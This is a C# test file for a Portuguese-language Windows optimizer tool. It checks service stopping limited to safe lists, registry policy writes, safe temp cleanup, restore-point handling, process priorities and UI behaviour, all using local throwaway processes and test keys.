        var gravados = ajustes.Concat(politicas).SelectMany(i => System.Text.RegularExpressions.Regex.Matches(i.Desligar ?? "", "GravarPol ('[^']+' '[^']+')").Cast<System.Text.RegularExpressions.Match>().Select(m => m.Groups[1].Value)).ToList();
        Verificar(gravados.Count > 40 && gravados.Distinct(StringComparer.OrdinalIgnoreCase).Count() == gravados.Count, "nenhuma política repetida entre as abas");
        foreach (var n in new[] { "Hibernação", "Indexação da pesquisa", "Integridade de memória" })
            Console.WriteLine("       " + n + ": " + trocas.Single(i => i.Nome == n).Status);
        var turbo = Sistema.ServicosTurbo();
        Console.WriteLine("       turbo pararia: " + string.Join(", ", turbo));
        // Nada de rede, áudio, segurança ou acesso remoto, nem arrastado por dependência.
        Verificar(turbo.All(n => Sistema.Dispensaveis.Contains(n, StringComparer.OrdinalIgnoreCase)), "turbo só para serviços da lista");
        var turboJogo = Sistema.ServicosTurbo(true);
        Console.WriteLine("       modo jogo pararia também: " + string.Join(", ", turboJogo.Except(turbo)));
        Verificar(turbo.All(turboJogo.Contains) && turboJogo.Except(turbo).All(Sistema.DispensaveisJogo.Contains), "modo jogo só para serviços da lista");
        // Serviços de áudio, Bluetooth, USB, Wi-Fi e cabo, e tudo de que eles dependem.
        var essenciais = new System.Collections.Generic.HashSet<string>(StringComparer.OrdinalIgnoreCase);
        Action<System.ServiceProcess.ServiceController> juntar = null;
        juntar = x => { if (essenciais.Add(x.ServiceName)) foreach (var d in x.ServicesDependedOn) juntar(d); };
        var nomesEssenciais = new[] { "Audiosrv", "AudioEndpointBuilder", "bthserv", "BTAGService", "BthAvctpSvc", "BluetoothUserService", "DeviceAssociationService", "DevicesFlowUserSvc", "hidserv", "PlugPlay",
            "WlanSvc", "dot3svc", "NlaSvc", "netprofm", "nsi", "Dhcp", "Dnscache", "Wcmsvc", "RmSvc", "LanmanWorkstation", "iphlpsvc", "WinHttpAutoProxySvc", "RasMan", "SSDPSRV", "wcncsvc", "StiSvc", "PhoneSvc", "lfsvc" };
        foreach (var x in System.ServiceProcess.ServiceController.GetServices().Where(x => nomesEssenciais.Contains(x.ServiceName.Split('_')[0]))) juntar(x);
        Verificar(essenciais.Count > 20 && !Sistema.Dispensaveis.Concat(Sistema.DispensaveisJogo).Any(essenciais.Contains), "turbo não para áudio, Bluetooth, USB nem internet");
        Verificar(new[] { "FxSound", "RAVCpl64", "RtkAudUService64", "lghub_agent", "SteelSeriesGG", "openvpn-gui" }.All(Sistema.Conexao)
            && !new[] { "brave", "claude", "Dropbox", "EXCEL", "ms-teams", "steam", "copilotapp", "msedge", "node", "OneDrive", "web-agent" }.Any(Sistema.Conexao), "reconhecer programas de áudio e rede");
        Verificar(new[] { "SynTPEnh", "ETDCtrl", "nvda", "DS4Windows", "avastui", "egui", "FxSound" }.All(Sistema.Essencial)
            && !new[] { "brave", "claude", "NVIDIA App", "steam", "preset", "javaw", "Teams", "web-agent" }.Any(Sistema.Essencial), "nunca fechar touchpad, controle, leitor de tela e antivírus");
        Verificar(Sistema.Duracao(new TimeSpan(0, 3, 7, 59)) == "03:07:59" && Sistema.Duracao(new TimeSpan(1, 2, 5, 0)) == "26:05:00" && Sistema.Duracao(new TimeSpan(7, 0, 0, 0)) == "168:00:00", "tempo ligado em hh:mm:ss");
        TestarPartidas();
        var geral = Sistema.VisaoGeral();
        foreach (var i in geral) Console.WriteLine("       " + i.Nome + ": " + i.Status + " [" + i.Detalhe + "]");
        Verificar(geral.Count > 12 && !geral.Any(i => i.Status == "O Windows não informou") && geral.All(i => i.Detalhe != "Pode melhorar" || i.Extra != ""), "visão geral completa e com dicas");
        // Outros Windows, simulados pelo número da versão.
        Verificar(Sistema.NomeWindows(26300, "Professional", "26H2") == "Windows 11 Pro 26H2" && Sistema.NomeWindows(19045, "CoreSingleLanguage", "22H2") == "Windows 10 Home 22H2", "reconhecer versão e edição");
        Verificar(Sistema.Compativel(19045, "Client") && Sistema.Compativel(17763, "Client") && Sistema.Compativel(22000, "Client")
            && !Sistema.Compativel(7601, "Client") && !Sistema.Compativel(9600, "Client") && !Sistema.Compativel(14393, "Client") && !Sistema.Compativel(26100, "Server") && !Sistema.Compativel(0, ""), "recusar Windows antigo e Server");
        var porVersao = Sistema.Politica("x", "", "", "sub|sempre|1", "sub|futura|1|" + (Sistema.Build + 1), "sub|atual|1|" + Sistema.Build);
        Verificar(Sistema.TipoDisco(13, 4) == "eMMC" && Sistema.TipoDisco(11, 4) == "SSD SATA" && Sistema.TipoDisco(8, 4) == "SSD" && Sistema.TipoDisco(17, 4) == "SSD NVMe" && Sistema.TipoDisco(11, 3) == "HD", "tipo de disco");
        Verificar(porVersao.Desligar.Contains("sempre") && porVersao.Desligar.Contains("atual") && !porVersao.Desligar.Contains("futura") && !porVersao.Ligar.Contains("futura"), "pular política que não existe neste Windows");
        Console.WriteLine("       este PC: " + Sistema.EsteWindows + ", compatível: " + Sistema.EsteCompativel);
        Verificar(Sistema.VoltarPonto(Sistema.Pontos().Take(0).ToList()).StartsWith("Marque"), "voltar exige um ponto marcado");
        Verificar(Sistema.Pontos().Single().Nome.Contains("ainda não") && Sistema.ExcluirPontos(Sistema.Pontos()).StartsWith("Marque"), "sem leitura, avisa e não exclui nada");
        Sistema.SalvarLinhas("pontos.txt", new string[0]);
        Verificar(Sistema.Pontos().Single().Nome.Contains("não tem"), "PC sem pontos");
        Sistema.SalvarLinhas("pontos.txt", new[] { "17|29/12/2026 11:05|Otimizador | teste", "16|28/12/2026 11:44|Agendado" });
        Verificar(Sistema.Pontos().Count == 2 && Sistema.Pontos()[0].Status == "17" && Sistema.Pontos()[0].Nome == "Otimizador | teste", "ler a lista de pontos");
        File.Delete(Path.Combine(Sistema.Pasta, "pontos.txt"));
        // Pontos de mentira: a função do Windows e a lista são trocadas por outras, e só os marcados podem sair.
        const string falsos = "\n$script:p=@(15,16,17); function Get-ComputerRestorePoint { $script:p | ForEach-Object { [pscustomobject]@{SequenceNumber=$_} } }\nfunction ApagarPonto($n){ if($n -ne 99){ $script:p=@($script:p | Where-Object { $_ -ne $n }) } }\n";
        string soFuncoes = Sistema.ComandoExcluir(new int[0]).Replace("ExcluirPontos @()", "");
        Func<string, int> simular = passo => Ps("Invoke-Expression ([Console]::In.ReadToEnd())", "$ErrorActionPreference='Stop'\n" + soFuncoes + falsos + passo);
        Verificar(simular("ExcluirPontos @(15,17); if(($script:p -join ',') -ne '16'){ exit 5 }") == 0, "excluir só os pontos marcados");
        Verificar(simular("$script:p+=99; $e=0; try { ExcluirPontos @(99) } catch { $e=7 }; exit $e") == 7, "ponto que o Windows não excluiu vira aviso");
        // Número que não existe, sem administrador: só confere que a função do Windows é encontrada e recusa.
        Verificar(Ps("Invoke-Expression ([Console]::In.ReadToEnd())", soFuncoes + "\nif((ApagarPonto 987654321) -ne 0){ exit 3 }") == 3, "função do Windows para excluir ponto");

        // Mesmas funções, apontadas para a chave de teste do usuário.
        var politica = Sistema.Politica("x", "", "", "sub|v|7");
        string funcoes = Sistema.Funcoes.Replace(@"HKLM:\", @"HKCU:\" + Chave + @"\");
        try
        {
            Ps("Invoke-Expression ([Console]::In.ReadToEnd())", funcoes + politica.Desligar);
            using (var k = Registry.CurrentUser.OpenSubKey(Chave + @"\sub")) Verificar(k != null && 7.Equals(k.GetValue("v")), "gravar política");
            Ps("Invoke-Expression ([Console]::In.ReadToEnd())", funcoes + politica.Ligar);
            using (var k = Registry.CurrentUser.OpenSubKey(Chave + @"\sub")) Verificar(k != null && k.GetValue("v") == null, "remover política");
        }
        finally { Registry.CurrentUser.DeleteSubKeyTree(Chave, false); }

        // Limpeza numa pasta criada aqui, com um atalho de pasta apontando para fora dela.
        string raiz = Path.Combine(Path.GetTempPath(), "otimizador-limpeza-" + Process.GetCurrentProcess().Id), alvo = raiz + "\\alvo", fora = raiz + "\\fora";
        Directory.CreateDirectory(alvo + "\\sub"); Directory.CreateDirectory(fora);
        foreach (var f in new[] { alvo + "\\a.tmp", alvo + "\\sub\\b.tmp", alvo + "\\leitura.tmp", alvo + "\\aberto.tmp", fora + "\\intacto.txt" }) File.WriteAllText(f, "x");
        File.SetAttributes(alvo + "\\leitura.tmp", FileAttributes.ReadOnly);
        try
        {
            Ps("New-Item -ItemType Junction -Path '" + alvo + "\\atalho' -Target '" + fora + "' | Out-Null", "");
            // Aberto do jeito mais permissivo, em que o Windows deixaria apagar.
            using (new FileStream(alvo + "\\aberto.tmp", FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete))
                Ps("Invoke-Expression ([Console]::In.ReadToEnd())", Sistema.Funcoes + "LimparPasta '" + alvo + "'");
            Verificar(File.Exists(alvo + "\\aberto.tmp"), "limpeza mantém arquivo aberto");
            Verificar(Directory.GetFiles(alvo).Length == 1 && !Directory.Exists(alvo + "\\sub"), "limpeza apaga todo o resto");
            Verificar(Directory.Exists(alvo + "\\atalho") && File.Exists(fora + "\\intacto.txt"), "limpeza não segue atalho");
        }
        finally { if (Directory.Exists(alvo + "\\atalho")) Directory.Delete(alvo + "\\atalho"); Directory.Delete(raiz, true); }

        // Vigia: reabre quando a janela é encerrada, para quando o modo jogo acaba e desiste se ela cair sem parar.
        Func<string, Process> falsa = n => Process.Start(new ProcessStartInfo("ping.exe", "-n " + n + " 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true });
        int reaberturas = 0, desistiu = 0;
        Process primeira = falsa("60"), segunda = null;
        var vigia = System.Threading.Tasks.Task.Run(() => Sistema.Vigiar(primeira, () => reaberturas == 0 || segunda == null, () => { reaberturas++; return segunda = falsa("60"); }, () => desistiu++));
        Thread.Sleep(300);
        Verificar(reaberturas == 0, "vigia não reabre com a janela aberta");
        primeira.Kill();
        Verificar(vigia.Wait(5000) && reaberturas == 1 && desistiu == 0 && !segunda.HasExited, "vigia reabre e termina com o modo jogo");
        segunda.Kill();
        reaberturas = 0;
        Sistema.Vigiar(null, () => true, () => { reaberturas++; var p = falsa("60"); p.Kill(); return p; }, () => desistiu++);
        Verificar(reaberturas == 4 && desistiu == 1, "vigia desiste se a janela cair sem parar");

        Sistema.Vigiar(null, () => true, () => { throw new FileNotFoundException(); }, () => desistiu++);
        Verificar(desistiu == 2, "vigia devolve a tela se o .exe sumir");

        Verificar(new[] { @"C:\Users\a\AppData\Local\Temp\", @"C:\Temp", @"C:\Users\a\AppData\Local\Temp\2\", @"D:\tmp\" }.All(Sistema.PastaTemporaria)
            && !new[] { @"C:\Users\a\", @"C:\Windows\", @"C:\", @"C:\Users\temporario\", "" }.Any(Sistema.PastaTemporaria), "nunca esvaziar pasta que não é temporária");
        if (!Sistema.TurboLigado)
        {
            string marca = Path.Combine(Sistema.Pasta, "turbo.txt");
            Sistema.SalvarLinhas("turbo.txt", new string[0]);
            bool atual = Sistema.TurboLigado;
            File.SetLastWriteTime(marca, DateTime.Now.AddYears(-1));
            Verificar(atual && !Sistema.TurboLigado && Sistema.SobrouTurbo, "reiniciar o PC encerra o turbo");
            // Inicialização Rápida: o PC foi desligado, mas o tempo ligado não zerou; os serviços parados pelo turbo precisam voltar.
            string religar = System.ServiceProcess.ServiceController.GetServices().First(s => s.Status == System.ServiceProcess.ServiceControllerStatus.Stopped && s.StartType == System.ServiceProcess.ServiceStartMode.Manual).ServiceName;
            Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado", religar });
            File.SetLastWriteTime(marca, Sistema.EntrouEm.AddSeconds(-1));
            Console.WriteLine("       entrou no Windows em " + Sistema.EntrouEm + ", ligado há " + Sistema.Duracao(Sistema.LigadoHa));
            Verificar(Sistema.EntrouEm > DateTime.Now.AddMonths(-3) && Sistema.EntrouEm < DateTime.Now && !Sistema.TurboLigado && Sistema.SobrouTurbo && !Sistema.Economizando, "desligar o PC encerra o turbo, mesmo com a Inicialização Rápida");
            Verificar(Sistema.LigadoHa <= Sistema.SemReiniciar && Sistema.LigadoHa >= DateTime.Now - Sistema.EntrouEm, "ligado há conta desde que o PC ligou (Windows sem reiniciar há " + Sistema.Duracao(Sistema.SemReiniciar) + ")");
            if (Sistema.EntrouEm.AddSeconds(-1) > DateTime.Now - Sistema.SemReiniciar) Verificar(Sistema.ParadosPeloTurbo().SequenceEqual(new[] { religar }), "serviço que ficou parado depois da Inicialização Rápida é lembrado");
            Verificar(Sistema.ArrumarSobra(false) == "" && !Sistema.SobrouTurbo, "sem religar, não pergunta de novo");
            // Serviço que já fica parado normalmente: depois de reiniciar, desligar o turbo não pode pedir administrador para ligá-lo.
            string parado = System.ServiceProcess.ServiceController.GetServices().First(s => s.Status == System.ServiceProcess.ServiceControllerStatus.Stopped && s.StartType == System.ServiceProcess.ServiceStartMode.Manual).ServiceName;
            Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado", parado });
            File.SetLastWriteTime(marca, DateTime.Now.AddYears(-1));
            var desligar = System.Threading.Tasks.Task.Run((Func<string>)Sistema.DesligarTurbo);
            Verificar(desligar.Wait(10000) && !Sistema.SobrouTurbo, "desligar o turbo depois de reiniciar não religa serviço à toa");
            File.Delete(marca);
        }

        // Prioridade: só mexe em processos criados aqui, e só se o modo jogo não estiver em uso.
        if (!Sistema.ModoJogo && Sistema.LerLinhas("prioridades.txt").Length == 0)
        {
            // Com janela, como um jogo: sem ela o Windows não registra prioridade de vídeo.
            Func<Process> comJanela = () => Process.Start(new ProcessStartInfo(System.Reflection.Assembly.GetExecutingAssembly().Location, "--dormir") { UseShellExecute = false, CreateNoWindow = true });
            Process alto = comJanela(), baixo = comJanela();
            Thread.Sleep(1500);
            Func<Process, int[]> estado = p => { int v, m = 0; D3DKMTGetProcessSchedulingPriorityClass(p.Handle, out v); GetProcessInformation(p.Handle, 0, ref m, 4); p.Refresh(); return new[] { (int)p.PriorityClass, v, m }; };
            var antes = estado(baixo);
            bool aceitou = Sistema.Priorizar(alto, "jogo") && Sistema.Priorizar(baixo, "outro") && Sistema.Priorizar(baixo, "jogo");
            int[] a = estado(alto), b = estado(baixo);
            Console.WriteLine("       CPU/vídeo/RAM: normal " + string.Join("/", antes) + ", jogo " + string.Join("/", a) + ", outro " + string.Join("/", b));
            Verificar(aceitou && a[0] == (int)ProcessPriorityClass.High && a[1] > antes[1] && b[0] == (int)ProcessPriorityClass.BelowNormal && b[1] < antes[1] && b[2] < antes[2], "jogo sobe e os outros descem");
            Verificar(Sistema.ResumoPrioridade().Contains(alto.ProcessName), "resumo cita o jogo");
            Func<Process, bool> economico = p => { var e = new[] { 1, 0, 0 }; return GetProcessInformation(p.Handle, 4, e, 12) && (e[1] & e[2] & 1) == 1; };
            bool ecoCerto = economico(baixo) && !economico(alto);
            Sistema.RestaurarPrioridades();
            Verificar(estado(alto).SequenceEqual(antes) && estado(baixo).SequenceEqual(antes) && Sistema.LerLinhas("prioridades.txt").Length == 0, "prioridades voltam ao original");
            Verificar(ecoCerto && !economico(baixo), "os outros ficam no modo econômico, e só durante o jogo");
            alto.Kill(); baixo.Kill();
        }

        Verificar(Sistema.NaoEJogo("steam", @"C:\Jogos\CS2.lnk") && Sistema.NaoEJogo("chrome", @"C:\Jogos\CS2.lnk") && !Sistema.NaoEJogo("cs2", @"C:\Jogos\CS2.lnk") && !Sistema.NaoEJogo("chrome", @"C:\Apps\chrome.exe"), "launcher e navegador não ganham prioridade de jogo");

        // Exceção: o auxiliar aberto pelo aplicativo mantido fica; outro com o mesmo nome fecha.
        string sufixo = Process.GetCurrentProcess().Id.ToString(), pai = "otimizador-pai-" + sufixo, aux = "otimizador-aux-" + sufixo, tmp = Path.GetTempPath();
        File.Copy(Path.Combine(Environment.SystemDirectory, "cmd.exe"), tmp + pai + ".exe"); File.Copy(Path.Combine(Environment.SystemDirectory, "PING.EXE"), tmp + aux + ".exe");
        try
        {
            Process.Start(new ProcessStartInfo(tmp + pai + ".exe", "/c \"" + tmp + aux + ".exe\" -n 60 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true });
            Thread.Sleep(700);
            var filho = Process.GetProcessesByName(aux);
            Process.Start(new ProcessStartInfo(tmp + aux + ".exe", "-n 60 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true });
            Thread.Sleep(300);
            bool dois = filho.Length == 1 && Process.GetProcessesByName(aux).Length == 2;
            var porPai = Process.GetProcessesByName(aux).Select(p => Sistema.AbertoPorOutro(p.Id)).ToList();
            Verificar(porPai.Contains(true) && !Process.GetProcessesByName("svchost").Any(p => Sistema.AbertoPorOutro(p.Id)), "percebe quando foi aberto por um programa que o turbo fecha");
            string erro = Sistema.Fechar(aux, true, Sistema.ComAuxiliares(new[] { pai }));
            var restou = Process.GetProcessesByName(aux);
            Verificar(dois && erro == null && restou.Length == 1 && restou[0].Id == filho[0].Id, "exceção mantém o aplicativo e o auxiliar dele");
        }
        finally
        {
            foreach (var p in Process.GetProcessesByName(pai).Concat(Process.GetProcessesByName(aux))) try { p.Kill(); p.WaitForExit(); } catch (InvalidOperationException) { }
            File.Delete(tmp + pai + ".exe"); File.Delete(tmp + aux + ".exe");
        }
        // O que volta: fecha o que estava na lista; fica o que não estava, a exceção, o jogo e o que foi aberto por um programa novo.
        string volta = "otimizador-volta-" + sufixo, novo = "otimizador-novo-" + sufixo, ping = Path.Combine(Environment.SystemDirectory, "PING.EXE");
        File.Copy(ping, tmp + volta + ".exe"); File.Copy(Path.Combine(Environment.SystemDirectory, "cmd.exe"), tmp + novo + ".exe");
        try
        {
            // Aberto por um cmd que sai logo, como faz uma tarefa: sem isso, o "pai" seria este teste.
            Func<Process> reabrir = () =>
            {
                var antes = Process.GetProcessesByName(volta).Select(p => p.Id).ToList();
                Process.Start(new ProcessStartInfo("cmd.exe", "/c start \"\" /b \"" + tmp + volta + ".exe\" -n 60 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true }).WaitForExit();
                Thread.Sleep(300);
                return Process.GetProcessesByName(volta).Single(p => !antes.Contains(p.Id));
            };
            Sistema.SalvarLinhas("fechados.txt", new[] { volta });
            var solto = reabrir();
            Process.Start(new ProcessStartInfo(tmp + novo + ".exe", "/c \"" + tmp + volta + ".exe\" -n 60 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true });
            Thread.Sleep(500);
            Verificar(Process.GetProcessesByName(volta).Length == 2 && Sistema.Reabertos().SequenceEqual(new[] { solto.Id }), "só fecha o que estava aberto; o aberto por programa novo fica");
            Sistema.SalvarLinhas("excecoes.txt", new[] { volta });
            bool excecao = Sistema.Reabertos().Count == 0;
            File.Delete(Path.Combine(Sistema.Pasta, "excecoes.txt"));
            Sistema.SalvarLinhas("jogos.txt", new[] { tmp + volta + ".exe||" });
            bool doJogo = Sistema.Reabertos().Count == 0;
            string lnk = tmp + "otimizador-atalho-" + sufixo + ".lnk";
            dynamic a = ((dynamic)Activator.CreateInstance(Type.GetTypeFromProgID("WScript.Shell"))).CreateShortcut(lnk);
            a.TargetPath = ping; a.Arguments = "--processStart " + volta + ".exe"; a.Save();
            Sistema.SalvarLinhas("jogos.txt", new[] { lnk });
            bool doAtalho = Sistema.Reabertos().Count == 0;
            File.Delete(lnk); File.Delete(Path.Combine(Sistema.Pasta, "jogos.txt"));
            Verificar(excecao && doJogo && doAtalho, "exceção, jogo e atalho do jogo não são fechados");
            Sistema.FecharReabertos();
            Verificar(solto.HasExited && Process.GetProcessesByName(volta).Length == 1, "o que voltou é fechado de novo");
            Sistema.SalvarLinhas("fechados.txt", new[] { "outro" });
            var fica = reabrir();
            Sistema.FecharReabertos();
            Verificar(!fica.HasExited, "programa que não estava na lista não é fechado");
            var hora = DateTime.Now;
            Verificar(Enumerable.Range(0, 5).All(i => !Sistema.Insiste("x", hora.AddSeconds(i * 10))) && Sistema.Insiste("x", hora.AddSeconds(50)) && !Sistema.Insiste("x", hora.AddSeconds(200)), "desiste de quem volta sem parar");
        }
        finally
        {
            foreach (var p in Process.GetProcessesByName(novo).Concat(Process.GetProcessesByName(volta))) try { p.Kill(); p.WaitForExit(); } catch (InvalidOperationException) { }
            File.Delete(tmp + volta + ".exe"); File.Delete(tmp + novo + ".exe"); File.Delete(Path.Combine(Sistema.Pasta, "fechados.txt"));
        }
        // Guarda dos serviços: ignora o que não é da lista fixa e sai sozinha quando o turbo desliga.
        Verificar(Sistema.Permitidos(new[] { "WSearch", "WinDefend", "Audiosrv", "wuauserv" }).SequenceEqual(new[] { "WSearch", "wuauserv" }), "guarda recusa serviço fora da lista");
        if (!Sistema.GuardaAtiva)
        {
            Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado", "WinDefend" });
            var guarda = System.Threading.Tasks.Task.Run(() => Sistema.GuardarServicos(Sistema.Pasta));
            Thread.Sleep(1500);
            bool ativa = Sistema.GuardaAtiva;
            var saida = System.Threading.Tasks.Task.Run((Func<string>)Sistema.DesligarTurbo);
            Verificar(ativa && saida.Wait(15000) && guarda.Wait(5000) && !Sistema.GuardaAtiva && !Sistema.TurboLigado, "encerrar o turbo usa a guarda, sem pedir administrador");
            // Windows avisando que vai encerrar a sessão: a guarda religa e sai antes, com o turbo ainda marcado.
            Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado", "WinDefend" });
            guarda = System.Threading.Tasks.Task.Run(() => Sistema.GuardarServicos(Sistema.Pasta));
            Thread.Sleep(1500);
            int avisadas = 0;
            for (IntPtr h = IntPtr.Zero; (h = FindWindowExW(IntPtr.Zero, h, null, null)) != IntPtr.Zero;)
            {
                int dono;
                var classe = new System.Text.StringBuilder(200);
                GetWindowThreadProcessId(h, out dono);
                GetClassNameW(h, classe, 200);
                if (dono == Process.GetCurrentProcess().Id && classe.ToString().Contains("BroadcastEventWindow")) { avisadas++; SendMessageW(h, 0x11, IntPtr.Zero, IntPtr.Zero); }
            }
            Verificar(avisadas > 0 && guarda.Wait(3000) && Sistema.TurboLigado, "guarda religa os serviços ao sair do Windows");
            File.Delete(Path.Combine(Sistema.Pasta, "turbo.txt"));
        }
        TestarResultado();
        string lista = "teste-" + sufixo + ".txt";
        Sistema.SalvarLinhas(lista, new[] { @"C:\Jogos\Ação\jogo.exe", "b" });
        Verificar(Sistema.LerLinhas(lista).SequenceEqual(new[] { @"C:\Jogos\Ação\jogo.exe", "b" }) && Sistema.LerLinhas("nao-existe").Length == 0, "salvar e ler listas");
        File.Delete(Path.Combine(Sistema.Pasta, lista));

        // Arquivo preso por um instante (antivírus, guarda dos serviços): espera em vez de falhar.
        Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado" });
        var preso = File.Open(Path.Combine(Sistema.Pasta, "turbo.txt"), FileMode.Open, FileAccess.Read, FileShare.Read);
        var soltar = new System.Threading.Timer(x => preso.Dispose(), null, 500, Timeout.Infinite);
        bool semErro = true;
        try { Sistema.SalvarLinhas("turbo.txt", new[] { "", "Desativado", "x" }); preso = File.Open(Path.Combine(Sistema.Pasta, "turbo.txt"), FileMode.Open, FileAccess.Read, FileShare.Read); soltar.Change(500, Timeout.Infinite); Sistema.DesligarTurbo(); } catch (IOException) { semErro = false; }
        soltar.Dispose(); preso.Dispose();
        Verificar(semErro && !Sistema.TurboLigado, "arquivo preso por um instante não impede ligar nem encerrar");

        // Jogos recentes: lista vazia, ordem, repetido com outra caixa, limite de cinco, linha em branco e remoção.
        Verificar(Sistema.Jogos().Count == 0, "sem jogos salvos");
        for (int i = 1; i <= 7; i++) Sistema.LembrarJogo(@"C:\Jogos\j" + i + ".exe");
        Verificar(string.Join(",", Sistema.Jogos().Select(Path.GetFileNameWithoutExtension)) == "j7,j6,j5,j4,j3", "cinco jogos mais recentes");
        Sistema.LembrarJogo(@"c:\jogos\J4.EXE");
        Verificar(string.Join(",", Sistema.Jogos().Select(Path.GetFileNameWithoutExtension)) == "J4,j7,j6,j5,j3", "jogo repetido sobe para o topo sem duplicar");
        Sistema.EsquecerJogo(@"C:\Jogos\j7.exe");
        Verificar(Sistema.Jogos().Count == 4 && !Sistema.Jogos().Any(x => x.Contains("j7")), "remover jogo da lista");
        Sistema.SalvarLinhas("jogos.txt", new[] { "", @"C:\a.exe", " ", @"C:\A.exe", @"C:\b.lnk" });
        Verificar(Sistema.Jogos().Count == 2, "lista antiga com linhas vazias e repetidas");

        // Cópia com nome único, para nunca fechar um processo do usuário.
        string nome = "otimizador-teste-" + Process.GetCurrentProcess().Id, exe = Path.Combine(Path.GetTempPath(), nome + ".exe");
        File.Copy(Path.Combine(Environment.SystemDirectory, "PING.EXE"), exe);
        try
        {
            Process.Start(new ProcessStartInfo(exe, "-n 60 127.0.0.1") { UseShellExecute = false, CreateNoWindow = true });
            Thread.Sleep(500);
            Verificar(Process.GetProcessesByName(nome).Length == 1 && Sistema.Fechar(nome) == null && Process.GetProcessesByName(nome).Length == 0, "fechar processo");
        }
        finally { File.Delete(exe); }

    }

    // O Windows só muda o zoom de verdade saindo da conta: aqui o Windows Forms acredita que ele é outro, e as letras crescem na mesma medida.
    static void FingirZoom(int zoom)
    {
        foreach (var t in new[] { typeof(Form).Assembly.GetType("System.Windows.Forms.DpiHelper"), typeof(Font).Assembly.GetType("System.Windows.Forms.DpiHelper") })
        {
            const System.Reflection.BindingFlags fixo = System.Reflection.BindingFlags.Static | System.Reflection.BindingFlags.NonPublic;
            t.GetField("isInitialized", fixo).SetValue(null, true);
            t.GetField("deviceDpi", fixo).SetValue(null, 96.0 * zoom / 100);
        }
    }
    static void AumentarLetras(Control raiz, float vezes)
    {
        var proprias = new List<KeyValuePair<Control, Font>>();
        Action<Control> andar = null;
        andar = c => { if (c.Parent == null || !c.Font.Equals(c.Parent.Font)) proprias.Add(new KeyValuePair<Control, Font>(c, c.Font)); foreach (Control f in c.Controls) andar(f); };
        andar(raiz);
        foreach (var x in proprias) x.Key.Font = new Font(x.Value.FontFamily, x.Value.Size * vezes, x.Value.Style);
    }

    // Com uma pasta como argumento, testa só as telas e salva uma imagem de cada uma. Pode rodar ao mesmo tempo que o resto.
    static void TestarTelas(string[] args)
    {
        Directory.CreateDirectory(args[0]);
        Application.EnableVisualStyles();
        // Como no programa aberto: sem isto, cada tela seria preenchida de fora da janela, bem mais devagar.
        System.Windows.Forms.WindowsFormsSynchronizationContext.AutoInstall = false;
        SynchronizationContext.SetSynchronizationContext(new WindowsFormsSynchronizationContext());
        if (args.Length > 1) FingirZoom(int.Parse(args[1]));
        var j = new Janela { LerPontosAoAbrir = false };
        if (args.Length > 1) AumentarLetras(j, int.Parse(args[1]) / 100f);
        // Duas partes do programa no mesmo arquivo ao mesmo tempo: nenhuma pode falhar nem perder a lista.
        int erradas = 0;
        System.Threading.Tasks.Parallel.For(0, 200, i => { try { if (i % 4 == 0) Sistema.SalvarLinhas("junto.txt", new[] { "a", "b" }); else { int n = Sistema.LerLinhas("junto.txt").Length; if (n != 0 && n != 2) Interlocked.Increment(ref erradas); } } catch (IOException) { Interlocked.Add(ref erradas, 1000); } });
        Console.WriteLine("       leituras no meio de uma gravação: " + erradas);
        Verificar(erradas < 1000, "ler e gravar ao mesmo tempo não dá erro");
        // Cartões dos apps e jogos: vazio, cheio, com "&" no nome e com arquivo que sumiu.
        Sistema.SalvarLinhas("jogos.txt", new string[0]);
        var quadroJogos = Achar(j, "Apps e jogos");
        Func<List<RadioButton>> cartoes = () => quadroJogos.Controls.OfType<RadioButton>().ToList();
        var resCaixa = (ComboBox)Achar(j, "Resolução no jogo");
        j.MostrarJogos();
        Verificar(cartoes().Count == 0 && quadroJogos.Controls.Count == 1 && quadroJogos.Controls[0].Text == "Adicionar app ou jogo..." && !resCaixa.Enabled, "sem jogos, só aparece Adicionar");
        string real = Path.Combine(Sistema.Pasta, "Ratchet & Clank.exe");
        File.WriteAllText(real, "");
        Sistema.SalvarLinhas("jogos.txt", new[] { real }.Concat(Enumerable.Range(1, 6).Select(i => @"C:\nao existe\j" + i + ".lnk")));
        j.MostrarJogos();
        Verificar(cartoes().Count == 5 && quadroJogos.Controls.Count == 6 && quadroJogos.Controls[5] is Button && cartoes()[0].Checked && cartoes()[0].Text == "Ratchet & Clank" && cartoes()[1].Text == "j1 (não encontrado)" && resCaixa.SelectedIndex == 0, "cinco cartões e adicionar no fim");
        string comIcone = Path.Combine(Environment.SystemDirectory, "notepad.exe");
        Func<string, string> desenho = a => { using (var b = new Bitmap(Sistema.Icone(a))) return b.Width + ":" + string.Join(",", Enumerable.Range(0, b.Width * b.Height).Where(i => i % 7 == 0).Select(i => b.GetPixel(i % b.Width, i / b.Width).ToArgb())); };
        Verificar(desenho(comIcone) != desenho(@"C:\nao existe\x.exe") && desenho(@"C:\nao existe\x.exe") == desenho(@"C:\nao existe\y.lnk") && cartoes().All(c => c.Image != null), "cada cartão mostra o ícone do programa");
        var cheiaCaixa = resCaixa.Parent.Controls.OfType<CheckBox>().Single();
        resCaixa.SelectedIndex = resCaixa.Items.Count - 1;
        string menor = resCaixa.Text;
        cartoes()[1].Checked = true;
        bool outroLimpo = resCaixa.SelectedIndex == 0 && !cheiaCaixa.Checked;
        cartoes()[0].Checked = true;
        Verificar(outroLimpo && resCaixa.Text == menor && cheiaCaixa.Checked && Sistema.TelaDoJogo(real) == menor + "|cheia", "cada jogo lembra a própria resolução e tela cheia");
        cartoes()[1].Checked = true;
        resCaixa.Parent.Controls.OfType<Button>().Single().PerformClick();
        if (Sistema.Jogos().Count == 5) Sistema.EsquecerJogo(@"C:\nao existe\j1.lnk"); // PerformClick não age com a janela escondida
        j.MostrarJogos();
        Verificar(cartoes().Count == 4 && cartoes()[1].Text.StartsWith("j2") && resCaixa.Text == menor, "tirar da lista não perde a escolha dos outros");
        // Tela cheia em uma janela comum, e a volta. Só pergunta ao Windows se aceita as resoluções: trocar de verdade piscaria a tela.
        var resolucoes = Sistema.Resolucoes();
        Console.WriteLine("       resoluções: " + string.Join("; ", resolucoes));
